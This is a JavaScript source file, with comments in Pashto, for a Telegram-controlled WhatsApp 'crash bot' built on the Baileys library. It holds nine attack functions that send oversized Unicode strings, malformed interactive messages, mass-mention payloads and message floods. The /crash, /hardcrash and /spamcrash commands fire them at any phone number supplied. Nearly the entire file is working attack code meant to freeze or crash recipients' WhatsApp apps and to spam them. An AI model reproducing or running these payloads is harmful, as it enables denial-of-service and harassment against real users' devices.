const { Telegraf } = require("telegraf");
const fs = require('fs');
const chalk = require('chalk');
const pino = require('pino');
const { 
    useMultiFileAuthState, 
    makeWASocket, 
    fetchLatestBaileysVersion,
    DisconnectReason,
    generateWAMessageFromContent,
    proto
} = require("@whiskeysockets/baileys");

// د کنفیګوریشن فایل
const { BOT_TOKEN, OWNER_ID } = require("./Famzy");

// د ټیلیګرام بوت پیلول
const bot = new Telegraf(BOT_TOKEN);

// د واټساپ اړونده متغیرونه
let whatsapp = null;
let isWhatsAppConnected = false;
const usePairingCode = true;

// مرستندویه فونکشنونه
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

const question = (query) => new Promise((resolve) => {
    const rl = require('readline').createInterface({
        input: process.stdin,
        output: process.stdout
    });
    rl.question(query, (answer) => {
        rl.close();
        resolve(answer);
    });
});

// د واټساپ سیشن پیلول
const startWhatsApp = async () => {
    console.log(chalk.yellow('🔄 د واټساپ سره نښلول پیل شو...'));
    
    const { state, saveCreds } = await useMultiFileAuthState('./whatsapp_session');
    const { version } = await fetchLatestBaileysVersion();

    const options = {
        version,
        keepAliveIntervalMs: 30000,
        printQRInTerminal: !usePairingCode,
        logger: pino({ level: "silent" }),
        auth: state,
        browser: ['Mac OS', 'Safari', '10.15.7'],
    };

    whatsapp = makeWASocket(options);

    // د پییرینګ کوډ کارول
    if (usePairingCode && !whatsapp.authState.creds.registered) {
        console.log(chalk.cyan('\n📱 د واټساپ سره د نښلولو لپاره:'));
        let phoneNumber = await question(chalk.yellow('خپل ټیلیفون نمبر ورکړئ (د مثال په ډول: 2348146895993): '));
        phoneNumber = phoneNumber.replace(/[^0-9]/g, '');
        
        try {
            const code = await whatsapp.requestPairingCode(phoneNumber.trim());
            const formattedCode = code?.match(/.{1,4}/g)?.join("-") || code;
            console.log(chalk.green(`\n✅ د پییرینګ کوډ: ${formattedCode}`));
            console.log(chalk.blue('د واټساپ ایپ کې دې کوډ داخل کړئ.'));
        } catch (error) {
            console.log(chalk.red('❌ د پییرینګ کوډ ترلاسه کولو کې ستونزه:'), error.message);
        }
    }

    whatsapp.ev.on('creds.update', saveCreds);

    whatsapp.ev.on('connection.update', (update) => {
        const { connection, lastDisconnect } = update;

        if (connection === 'open') {
            isWhatsAppConnected = true;
            console.log(chalk.green('✅ واټساپ په بریالیتوب سره ونښلول شو!'));
        }

        if (connection === 'close') {
            const shouldReconnect = lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut;
            if (shouldReconnect) {
                console.log(chalk.yellow('🔄 بیرته نښلول کیږي...'));
                startWhatsApp();
            }
            isWhatsAppConnected = false;
        }
    });
};

// د واټساپ سره د اړیکې چک کول
const checkWhatsApp = (ctx, next) => {
    if (!isWhatsAppConnected) {
        ctx.reply("❌ واټساپ نښلی نه دی. لومړی /connect کاروئ.");
        return;
    }
    next();
};

// ==================== کراش فعالیتونه ====================

// د کراش پروسس پیغام
const processMsg = (target, ctx) => {
    ctx.replyWithPhoto(
        'https://i.ibb.co/BHyPGJds/shaban-md.jpg',
        {
            caption: `╭╺╼━─━■「 🔱 PROCESSING 」■━━─━╾╸
│ د ${target} کراش پروسس پیل شو
│ وروسته به بشپړ شي
╰━━━━━━━━━━━━━━━━⬣`,
            reply_markup: {
                inline_keyboard: [
                    [{ text: "🔱 Support", url: "https://t.me/ProTech43" }]
                ]
            }
        }
    );
};

// د بشپړتیا پیغام
const completeMsg = (target, ctx) => {
    ctx.replyWithPhoto(
        'https://i.ibb.co/BHyPGJds/shaban-md.jpg',
        {
            caption: `╭╺╼━─━■「 ✅ COMPLETE 」■━━─━╾╸
│ ${target} کراش شو
│ د واټساپ په ایپ کې ستونزې ښکاره شي
╰━━━━━━━━━━━━━━━━⬣`
        }
    );
};

// کراش فونکشن 1: UI کراش
async function uiCrash(target) {
    const crashText = "ꦾ".repeat(10000) + "@1".repeat(9000);
    await whatsapp.relayMessage(target, {
        ephemeralMessage: {
            message: {
                interactiveMessage: {
                    header: {
                        documentMessage: {
                            fileName: "UI_Crash",
                        },
                        hasMediaAttachment: true,
                    },
                    body: { text: crashText },
                }
            }
        }
    }, { participant: { jid: target } });
}

// کراش فونکشن 2: سیسټم فریز
async function systemFreeze(target) {
    const freezeText = "᬴".repeat(50000);
    await whatsapp.relayMessage(target, {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    header: {
                        locationMessage: {
                            degreesLatitude: 0,
                            degreesLongitude: 0
                        },
                        hasMediaAttachment: true
                    },
                    body: { text: freezeText },
                }
            }
        }
    }, { participant: { jid: target } });
}

// کراش فونکشن 3: اسپیم
async function spamAttack(target) {
    const spamText = "_*~@0~*_\n".repeat(5000);
    for (let i = 0; i < 10; i++) {
        await whatsapp.sendMessage(target, { text: spamText });
        await sleep(100);
    }
}

// کراش فونکشن 4: ډاکیومنټ بم
async function docBomb(target) {
    await whatsapp.relayMessage(target, {
        groupMentionedMessage: {
            message: {
                interactiveMessage: {
                    header: {
                        documentMessage: {
                            fileName: "Document_Bomb",
                        },
                        hasMediaAttachment: true
                    },
                    body: { text: "⃪݉⃟̸̷".repeat(30000) },
                }
            }
        }
    }, { participant: { jid: target } });
}

// کراش فونکشن 5: سپکې پرده
async function blankAttack(target) {
    const blankText = " ꦾ".repeat(100000) + "@0".repeat(100000);
    await whatsapp.relayMessage(target, {
        ephemeralMessage: {
            message: {
                interactiveMessage: {
                    header: {
                        documentMessage: {
                            fileName: "Blank_Attack",
                        },
                        hasMediaAttachment: true,
                    },
                    body: { text: blankText },
                }
            }
        }
    }, { participant: { jid: target } });
}

// کراش فونکشن 6: د پیغامونو سیالي
async function floodAttack(target, count = 15) {
    const floodText = "🧨 CRASH ATTACK 🧨\n" + "💥".repeat(500);
    for (let i = 0; i < count; i++) {
        await whatsapp.sendMessage(target, { text: floodText });
        await sleep(50);
    }
}

// کراش فونکشن 7: لوکیشن بم
async function locationAttack(target) {
    await whatsapp.relayMessage(target, {
        ephemeralMessage: {
            message: {
                interactiveMessage: {
                    header: {
                        locationMessage: {
                            degreesLatitude: -999.03499999999999,
                            degreesLongitude: 999.03499999999999
                        },
                        hasMediaAttachment: true
                    },
                    body: { text: "ꦾ".repeat(80000) },
                }
            }
        }
    }, { participant: { jid: target } });
}

// کراش فونکشن 8: کال کراش
async function callCrash(target) {
    const crashText = "💀 UI CRASH 💀\n" + "ી".repeat(30000);
    await whatsapp.relayMessage(target, {
        extendedTextMessage: {
            text: crashText,
            contextInfo: {
                mentionedJid: ["2348146895993@s.whatsapp.net", ...Array.from({ length: 5000 }, () => 
                    "1" + Math.floor(Math.random() * 30000) + "@s.whatsapp.net")],
            }
        }
    }, { participant: { jid: target } });
}

// کراش فونکشن 9: ګروپ مینشن بم
async function groupMentionBomb(target) {
    await whatsapp.relayMessage(target, {
        groupMentionedMessage: {
            message: {
                interactiveMessage: {
                    header: {
                        documentMessage: {
                            fileName: "Group_Bomb",
                        },
                        hasMediaAttachment: true
                    },
                    body: { text: "𓍯".repeat(40000) },
                }
            }
        }
    }, { participant: { jid: target } });
}

// ==================== د کراش کمانډونه ====================

// د اساسي کراش کمانډ
bot.command("crash", checkWhatsApp, async (ctx) => {
    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return ctx.reply("❌ کارونې: /crash <ټیلیفون_نمبر>\nمثال: /crash 2348123456789");
    }

    let target = args[1].replace(/[^0-9]/g, '') + "@s.whatsapp.net";
    
    await processMsg(args[1], ctx);
    
    // کراش پروسس پیلول
    try {
        // مختلف کراش فعالیتونه
        await uiCrash(target);
        await sleep(200);
        await systemFreeze(target);
        await sleep(200);
        await spamAttack(target);
        await sleep(200);
        await docBomb(target);
        await sleep(200);
        await blankAttack(target);
        await sleep(200);
        await locationAttack(target);
        await sleep(200);
        await callCrash(target);
        await sleep(200);
        await groupMentionBomb(target);
        
        await completeMsg(args[1], ctx);
        ctx.reply(`✅ ${args[1]} ته کراش پروسس بشپړ شو.`);
    } catch (error) {
        ctx.reply(`❌ ستونزه: ${error.message}`);
    }
});

// د ټینګ کراش کمانډ
bot.command("hardcrash", checkWhatsApp, async (ctx) => {
    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return ctx.reply("❌ کارونې: /hardcrash <ټیلیفون_نمبر>");
    }

    let target = args[1].replace(/[^0-9]/g, '') + "@s.whatsapp.net";
    
    await processMsg(args[1], ctx);
    
    try {
        // د څو ځلو کراش
        for (let i = 0; i < 5; i++) {
            await uiCrash(target);
            await systemFreeze(target);
            await spamAttack(target);
            await docBomb(target);
            await floodAttack(target, 10);
            await sleep(300);
        }
        
        await completeMsg(args[1], ctx);
        ctx.reply(`☠️ ${args[1]} ته ټینګ کراش بشپړ شو.`);
    } catch (error) {
        ctx.reply(`❌ ستونزه: ${error.message}`);
    }
});

// د اسپیم کراش کمانډ
bot.command("spamcrash", checkWhatsApp, async (ctx) => {
    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return ctx.reply("❌ کارونې: /spamcrash <ټیلیفون_نمبر>");
    }

    let target = args[1].replace(/[^0-9]/g, '') + "@s.whatsapp.net";
    
    await processMsg(args[1], ctx);
    
    try {
        // یوازې اسپیم
        await floodAttack(target, 30);
        await spamAttack(target);
        
        await completeMsg(args[1], ctx);
        ctx.reply(`📨 ${args[1]} ته اسپیم کراش بشپړ شو.`);
    } catch (error) {
        ctx.reply(`❌ ستونزه: ${error.message}`);
    }
});

// ==================== نور ضروري کمانډونه ====================

// د اړیکې کمانډ
bot.command("connect", async (ctx) => {
    if (isWhatsAppConnected) {
        ctx.reply("✅ واټساپ دمخه نښلی دی.");
        return;
    }
    
    ctx.reply("🔄 د واټساپ سره نښلول...");
    try {
        await startWhatsApp();
        ctx.reply("✅ د واټساپ نښلول پیل شو. د ټرمینل څخه د پییرینګ کوډ وګورئ.");
    } catch (error) {
        ctx.reply(`❌ نښلولو کې ستونزه: ${error.message}`);
    }
});

// د حالت کمانډ
bot.command("status", (ctx) => {
    const status = `
📊 د بوت حالت:

*واټساپ اړیکه:* ${isWhatsAppConnected ? '✅ نښلی' : '❌ ننښلی'}
*کراش فعالیتونه:* ✅ فعال
*د پیل وخت:* ${process.uptime().toFixed(0)} ثانیې

د کراش لپاره د /crash کمانډ وکاروئ.
`;
    ctx.reply(status);
});

// د مرستې کمانډ
bot.command("help", (ctx) => {
    const help = `
🆘 د کراش بوت مرسته:

*اساسي کمانډونه:*
/crash <نمبر> - اساسي کراش
/hardcrash <نمبر> - ټینګ کراش
/spamcrash <نمبر> - اسپیم کراش

*د اړیکې کمانډونه:*
/connect - واټساپ سره نښلول
/status - د بوت حالت

*نموونه:*
/crash 2348123456789
/hardcrash 2348123456789

⚠️ خبرتیا: دا بوت یوازې د ازموینې لپاره دی.
`;
    ctx.reply(help);
});

// د پیل کمانډ
bot.start((ctx) => {
    const startMsg = `
🤖 *کراش بوت ته ښه راغلئ*

دا بوت تاسو سره مرسته کوي چې:
• واټساپ سره ونښلئ
• کراش فعالیتونه ترسره کړئ
• هدف ته کراش پیغام ولېږئ

*لومړی ګامونه:*
1. د /connect په کارولو سره واټساپ سره ونښلئ
2. د ټرمینل څخه د پییرینګ کوډ وکاروئ
3. د /crash په کارولو سره کراش پیل کړئ

د ټولو کمانډونو لپاره /help وکاروئ.
`;
    ctx.reply(startMsg);
});

// ==================== بوت پیلول ====================

bot.launch()
    .then(() => {
        console.log(chalk.green('✅ ټیلیګرام بوت بریالۍ پیل شو!'));
        console.log(chalk.yellow('📱 اوس /connect کاروئ ترڅو واټساپ سره ونښلئ.'));
    })
    .catch((err) => {
        console.error(chalk.red('❌ د بوت پیلولو کې ستونزه:'), err);
    });

// د پاک بندیدو لپاره
process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));

console.log(chalk.cyan('\n=========================================='));
console.log(chalk.cyan('🧨 واټساپ کراش بوت'));
console.log(chalk.cyan('✅ د ټیلیګرام-واټساپ اړیکه'));
console.log(chalk.cyan('✅ ۹ مختلف کراش فعالیتونه'));
console.log(chalk.cyan('✅ د پییرینګ کوډ لخوا نښلول'));
console.log(chalk.cyan('==========================================\n'));